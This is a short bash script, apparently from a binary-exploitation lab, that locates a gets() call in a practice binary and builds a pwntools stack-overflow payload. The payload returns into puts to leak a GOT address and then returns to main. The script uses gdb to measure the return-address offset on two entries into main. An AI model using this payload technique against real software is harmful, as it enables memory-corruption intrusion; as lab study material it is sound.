#!/usr/bin/env bash
set -uo pipefail
BIN=/root/lab2/targets/ex2a/ret2shellcode
W=/root/lab2/work/ret2shellcode
cd "$W"

GETS_CALL=$(objdump -d -M intel "$BIN" | sed -n '/<main>:/,/^$/p' | grep -E 'call.*<gets@plt>' | awk '{print $1}' | tr -d ':')
echo "call gets 指令地址 = 0x$GETS_CALL"

/usr/bin/python3 - "$BIN" > /tmp/r2s_two.txt <<'PY'
import sys
from pwn import ELF, context, p32
context.log_level = 'error'
e = ELF(sys.argv[1], checksec=False)
payload = b"A"*112 + p32(e.plt['puts']) + p32(e.symbols['main']) + p32(e.got['puts'])
sys.stdout.buffer.write(payload + b"\n" + b"BBBB" + b"\n")
PY

echo
echo "=== 第 1 次与第 2 次进 main 时的偏移 ==="
TERM=xterm gdb -q -batch \
  -ex 'set pagination off' \
  -ex "file $BIN" \
  -ex "break *0x$GETS_CALL" \
  -ex 'run < /tmp/r2s_two.txt' \
  -ex 'printf "第1次: eax(buf)=%#x ebp=%#x offset=%d\n", $eax, $ebp, ($ebp+4)-$eax' \
  -ex 'continue' \
  -ex 'printf "第2次: eax(buf)=%#x ebp=%#x offset=%d\n", $eax, $ebp, ($ebp+4)-$eax' \
  2>&1 | grep -vE "curses|Terminal features|Error disabling|libthread_db|Using host"
